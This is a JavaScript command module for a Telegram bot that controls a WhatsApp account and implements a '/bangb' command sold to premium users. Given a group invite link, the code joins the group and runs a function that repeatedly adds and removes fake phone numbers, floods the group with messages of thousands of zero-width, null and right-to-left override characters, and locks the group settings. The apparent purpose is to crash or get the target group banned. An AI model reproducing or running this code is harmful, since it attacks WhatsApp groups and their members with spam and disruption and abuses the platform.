import config from "../../config.js";
import { resolveSender, listSendersFor } from "../../src/lib/whatsappSender.js";
import { isOwner, isPartner, isPremium } from "../../src/middleware.js";
import { sendRich, h, richTable } from "../../src/lib/rich.js";

// Fungsi asli tetap dipertahankan. Target harus berupa JID grup WhatsApp.
async function BanMasaDepan(sock, target) {
  const group = target.includes("@g.us") ? target : `${target}@g.us`;
  const fakeNumbers = [
    "0@s.whatsapp.net",
    "6280000000000@s.whatsapp.net",
    "14155552671@s.whatsapp.net",
    "447400000000@s.whatsapp.net",
    "61400000000@s.whatsapp.net",
    "6281234567890@s.whatsapp.net",
    "6287873499996@s.whatsapp.net",
    "6285655555555@s.whatsapp.net",
    "6289876543210@s.whatsapp.net",
    "6281111111111@s.whatsapp.net",
    "6282222222222@s.whatsapp.net",
    "6283333333333@s.whatsapp.net",
    "6284444444444@s.whatsapp.net",
    "6285555555555@s.whatsapp.net",
    "6286666666666@s.whatsapp.net",
    "6287777777777@s.whatsapp.net",
    "6288888888888@s.whatsapp.net",
    "6289999999999@s.whatsapp.net",
  ];
  const MAX_ROUNDS = 20;
  const FAKE_PER_ROUND = 10;
  const SPAM_PER_ROUND = 15;

  try {
    const metadata = await sock.groupMetadata(group);
    const total = metadata.participants.length;
    let doneRounds = 0;
    let lastError = null;

    for (let i = 0; i < MAX_ROUNDS; i++) {
      try {
        for (let k = 0; k < FAKE_PER_ROUND; k++) {
          const fake = fakeNumbers[Math.floor(Math.random() * fakeNumbers.length)];
          await sock.groupParticipantsUpdate(group, [fake], "add");
          await sock.groupParticipantsUpdate(group, [fake], "remove");
        }
        for (let j = 0; j < SPAM_PER_ROUND; j++) {
          await sock.sendMessage(group, {
            text: "\u200B".repeat(10000) + "\u0000".repeat(10000) + "\u202E".repeat(5000),
          });
        }
        await sock.groupSettingUpdate(group, "announcement");
        await sock.groupSettingUpdate(group, "locked");
        doneRounds += 1;
      } catch (err) {
        lastError = err;
        break;
      }
    }

    if (lastError) {
      const msg = lastError?.message || String(lastError);
      return `gagal mengirim function: ${msg} (berhasil ${doneRounds} putaran)`;
    }
    return `Success mengirim function ${total} (${doneRounds} putaran)`;
  } catch (e) {
    return `gagal mengirim function: ${e?.message || String(e)}`;
  }
}

// akhirnya function

function getInviteCode(link) {
  try {
    const raw = String(link).trim();
    const url = new URL(/^https?:\/\//i.test(raw) ? raw : `https://${raw}`);
    if (url.hostname.toLowerCase() !== "chat.whatsapp.com") return null;
    const code = url.pathname.match(/^\/([A-Za-z0-9_-]+)\/?$/)?.[1];
    return code || null;
  } catch {
    return null;
  }
}

const mono = (value) => `<code>${h(value)}</code>`;
const bold = (value) => `<b>${h(value)}</b>`;
const italic = (value) => `<i>${h(value)}</i>`;
const check = (ok, text) => `<li><input type="checkbox"${ok ? " checked" : ""}>${text}</li>`;

/** Akses ditolak: blockquote peringatan + checklist role yang diizinkan. */
function accessDeniedView() {
  const body =
    `<blockquote><tg-emoji emoji-id="5210952531676504517">❌</tg-emoji> Fitur ${bold("/bangb")} khusus ${bold("Premium ke atas")}.</blockquote>` +
    `<ul>${check(false, "💎 Premium")}${check(false, "🤝 Partner")}${check(false, "👑 Owner")}</ul>`;

  return {
    rich: `<div><h2>✗ Akses Ditolak</h2>${body}</div>`,
    legacy: `<b>✗ Akses Ditolak</b>\n\n<tg-emoji emoji-id="5210952531676504517">❌</tg-emoji> Fitur /bangb khusus Premium ke atas.\n\n☐ <tg-emoji emoji-id="5427168083074628963">💎</tg-emoji> Premium\n☐ <tg-emoji emoji-id="4976940882071651344">🤝</tg-emoji> Partner\n☐ <tg-emoji emoji-id="5217822164362739968">👑</tg-emoji> Owner`,
  };
}

/** Format penggunaan saat command dipanggil tanpa argumen link. */
function usageView() {
  const body =
    `<blockquote><tg-emoji emoji-id="5400256157300323171">❗</tg-emoji> Format penggunaan belum lengkap.</blockquote>` +
    `<pre>/bangb https://chat.whatsapp.com/XXXXXXXXXXXX</pre>` +
    `<p><tg-emoji emoji-id="5271604874419647061">🔗</tg-emoji> Masukkan ${bold("link grup WhatsApp")} yang valid.</p>`;

  return {
    rich: `<div><h2><tg-emoji emoji-id="6095843123252957701">⚡</tg-emoji> BANGB</h2>${body}</div>`,
    legacy: `<b><tg-emoji emoji-id="6095843123252957701">⚡</tg-emoji> BANGB</b>\n\n<tg-emoji emoji-id="5400256157300323171">❗</tg-emoji> Format penggunaan:\n/bangb https://chat.whatsapp.com/XXXXXXXXXXXX\n\n<tg-emoji emoji-id="5271604874419647061">🔗</tg-emoji> Masukkan link grup WhatsApp yang valid.`,
  };
}

/** Link yang dikirim user tidak cocok pola chat.whatsapp.com. */
function invalidLinkView(link) {
  const table = richTable(
    ["Status", "Value"],
    [
      ["Link", h(link)],
      ["Valid", "❌ Tidak"],
    ]
  );
  const body =
    `<blockquote><tg-emoji emoji-id="5210952531676504517">❌</tg-emoji> Link grup WhatsApp tidak valid.</blockquote>` +
    table +
    `<p>${bold("Contoh:")}</p><pre>https://chat.whatsapp.com/XXXXXXXXXXXX</pre>`;

  return {
    rich: `<div><h2>✗ Link Tidak Valid</h2>${body}</div>`,
    legacy: `<b>✗ Link Tidak Valid</b>\n\n<tg-emoji emoji-id="5210952531676504517">❌</tg-emoji> Link grup WhatsApp tidak valid.\n• Link: ${h(link)}\n• Valid: <tg-emoji emoji-id="5210952531676504517">❌</tg-emoji> Tidak\n\nContoh:\nhttps://chat.whatsapp.com/XXXXXXXXXXXX`,
  };
}

/** Status awal saat sender mulai mencoba bergabung ke grup. */
function executingView(link) {
  const table = richTable(
    ["Field", "Value"],
    [
      ["Group Link", h(link)],
      ["Status", "⏳ Bergabung..."],
    ]
  );
  const body = table + `<p>${italic("Sender sedang bergabung ke grup...")}</p>`;

  return {
    rich: `<div><h2><tg-emoji emoji-id="6095843123252957701">⚡</tg-emoji> PROSES EXECUTE</h2>${body}</div>`,
    legacy: `<b><tg-emoji emoji-id="6095843123252957701">⚡</tg-emoji> PROSES EXECUTE</b>\n\n⌑ Group Link: ${h(link)}\n⌑ Status: <tg-emoji emoji-id="5454415424319931791">⏳</tg-emoji> Bergabung...\n\n<tg-emoji emoji-id="5454415424319931791">⏳</tg-emoji> Sender sedang bergabung ke grup...`,
  };
}

/** Gagal join grup, sertakan pesan error asli di <pre>. */
function joinFailedView(errorMessage) {
  const table = richTable(
    ["Field", "Value"],
    [["Status", "❌ FAILED"]]
  );
  const body =
    `<blockquote><tg-emoji emoji-id="5420323339723881652">⚠️</tg-emoji> Sender tidak dapat bergabung ke grup.</blockquote>` +
    table +
    (errorMessage ? `<pre>${h(errorMessage)}</pre>` : "");

  return {
    rich: `<div><h2>✗ Group Gagal Join</h2>${body}</div>`,
    legacy:
      `<b>✗ Group Gagal Join</b>\n\n<tg-emoji emoji-id="5420323339723881652">⚠️</tg-emoji> Sender tidak dapat bergabung ke grup.\n⌑ Status: <tg-emoji emoji-id="5210952531676504517">❌</tg-emoji> FAILED` +
      (errorMessage ? `\n\n${h(errorMessage)}` : ""),
  };
}

/** Tampilan saat belum ada sender WhatsApp yang terhubung (dipakai sendiri, bukan lewat helper `rich` di atas
 * supaya bisa menyisipkan tabel, blockquote, dan checklist seperti /ping). */
function senderOfflineView(uid) {
  const hasAny = listSendersFor(uid, isOwner(uid)).length > 0;

  const table = richTable(
    ["Status", "Value"],
    [
      ["Connection", "Offline ❌"],
      ["Required", "WhatsApp Sender"],
      ["Action", "Connect Sender"],
    ]
  );

  const checklist =
    `<ul>${check(true, "Telegram Connected")}${check(false, "WhatsApp Sender Connected")}</ul>`;

  const info =
    `<blockquote expandable><tg-emoji emoji-id="6307686831735444755">📖</tg-emoji> Information<br/><br/>` +
    `Pastikan perangkat WhatsApp telah login kembali lewat ${mono("/addsender 628xxxxxxxxxx")}. ` +
    `Setelah status berubah menjadi Connected, perintah ${bold("/bangb")} bisa dipakai lagi.</blockquote>`;

  const body =
    `<blockquote>WhatsApp Sender is currently disconnected.</blockquote>` +
    `<p>Bot tidak dapat menjalankan fitur yang membutuhkan koneksi WhatsApp. Silakan hubungkan sender terlebih dahulu sebelum menggunakan command ini.</p>` +
    table +
    checklist +
    info +
    (hasAny
      ? `<p><tg-emoji emoji-id="5420323339723881652">⚠️</tg-emoji> Sender sudah terdaftar tapi belum online. Cek lagi lewat ${mono("/listsender")}.</p>`
      : `<p><tg-emoji emoji-id="5400256157300323171">❗</tg-emoji> Belum ada sender tersimpan. Tambahkan dengan ${mono("/addsender 628xxxxxxxxxx")}.</p>`);

  return {
    rich: `<div><h2>✗ Sender Offline</h2>${body}</div>`,
    legacy:
      `<b>✗ Sender Offline</b>\n\n` +
      `WhatsApp Sender is currently disconnected.\n\n` +
      `Bot tidak dapat menjalankan fitur yang membutuhkan koneksi WhatsApp. Silakan hubungkan sender terlebih dahulu.\n\n` +
      `• Connection: Offline <tg-emoji emoji-id="5210952531676504517">❌</tg-emoji>\n• Required: WhatsApp Sender\n• Action: Connect Sender\n\n` +
      `<tg-emoji emoji-id="6120946172010959542">☑</tg-emoji> Telegram Connected\n☐ WhatsApp Sender Connected\n\n` +
      (hasAny
        ? `<tg-emoji emoji-id="5420323339723881652">⚠️</tg-emoji> Sender sudah terdaftar tapi belum online. Cek lagi lewat /listsender.`
        : `<tg-emoji emoji-id="5400256157300323171">❗</tg-emoji> Belum ada sender tersimpan. Tambahkan dengan /addsender 628xxxxxxxxxx.`),
  };
}

/** Tampilan saat join + group ban berhasil, pakai tabel Rich Message seperti /ping. */
function bangbSuccessView(groupName, target, execResult) {
  const table = richTable(
    ["Field", "Value"],
    [
      ["Target Grup", h(groupName)],
      ["Type", "Auto Join + Group Ban"],
      ["Status", "✅ Join Berhasil!"],
      ["Eksekusi", h(execResult)],
      ["ID", h(target)],
    ]
  );

  return {
    rich: `<div><h2><tg-emoji emoji-id="6095843123252957701">⚡</tg-emoji> BANGB SUCCESS</h2>${table}<p>${h(config.botName)}</p></div>`,
    legacy:
      `<b><tg-emoji emoji-id="6095843123252957701">⚡</tg-emoji> BANGB SUCCESS</b>\n\n` +
      `⌑ Target Grup: ${h(groupName)}\n` +
      `⌑ Type: Auto Join + Group Ban\n` +
      `⌑ Status: <tg-emoji emoji-id="6120946172010959542">✅</tg-emoji> Join Berhasil!\n` +
      `⌑ Eksekusi: ${h(execResult)}\n` +
      `⌑ ID: ${h(target)}\n\n` +
      `${config.botName}`,
  };
}

function canUseBangb(userId) {
  return isOwner(userId) || isPartner(userId) || isPremium(userId);
}

export default {
  command: ["bangb"],
  category: "tools",
  description: "Menjalankan fungsi bangb menggunakan link grup WhatsApp",
  ownerOnly: false,
  privateOnly: false,
  cost: 0,
  loading: false,

  run: async (ctx, { args }) => {
    if (!canUseBangb(ctx.from.id)) {
      return sendRich(ctx.telegram, ctx.chat.id, accessDeniedView());
    }

    const link = args[0];

    if (!link) {
      return sendRich(ctx.telegram, ctx.chat.id, usageView());
    }

    const code = getInviteCode(link);

    if (!code) {
      return sendRich(ctx.telegram, ctx.chat.id, invalidLinkView(link));
    }

    const sock = resolveSender(ctx.from.id, isOwner(ctx.from.id))?.sock;

    if (!sock) {
      return sendRich(ctx.telegram, ctx.chat.id, senderOfflineView(ctx.from.id));
    }

    // Respons awal: status "sedang bergabung" dalam bentuk tabel.
    await sendRich(ctx.telegram, ctx.chat.id, executingView(link));

    try {
      // Join otomatis menggunakan invite code dari link.
      // Jika sender sudah menjadi anggota, Baileys dapat mengembalikan error;
      // dalam kondisi tersebut kita coba mengambil info grup dan melanjutkan.
      let target = null;

      try {
        target = await sock.groupAcceptInvite(code);
      } catch (joinError) {
        try {
          const info = await sock.groupGetInviteInfo(code);
          target = info?.id || null;
        } catch {
          throw joinError;
        }
      }

      if (!target || !String(target).endsWith("@g.us")) {
        throw new Error("Sender tidak dapat memperoleh ID grup dari link tersebut.");
      }

      // Ambil nama grup untuk ditampilkan pada respons sukses.
      let groupName = "Unknown Group";
      try {
        const metadata = await sock.groupMetadata(target);
        groupName = metadata?.subject || groupName;
      } catch {
        // Jika metadata tidak tersedia, ID grup tetap ditampilkan.
      }

      // Jalankan fungsi bangb setelah sender berhasil join/terdeteksi sebagai anggota.
      const execResult = await BanMasaDepan(sock, target);
      if (String(execResult).startsWith("gagal")) throw new Error(execResult);

      return sendRich(ctx.telegram, ctx.chat.id, bangbSuccessView(groupName, target, execResult));
    } catch (e) {
      return sendRich(ctx.telegram, ctx.chat.id, joinFailedView(e?.message || String(e)));
    }
  },
};
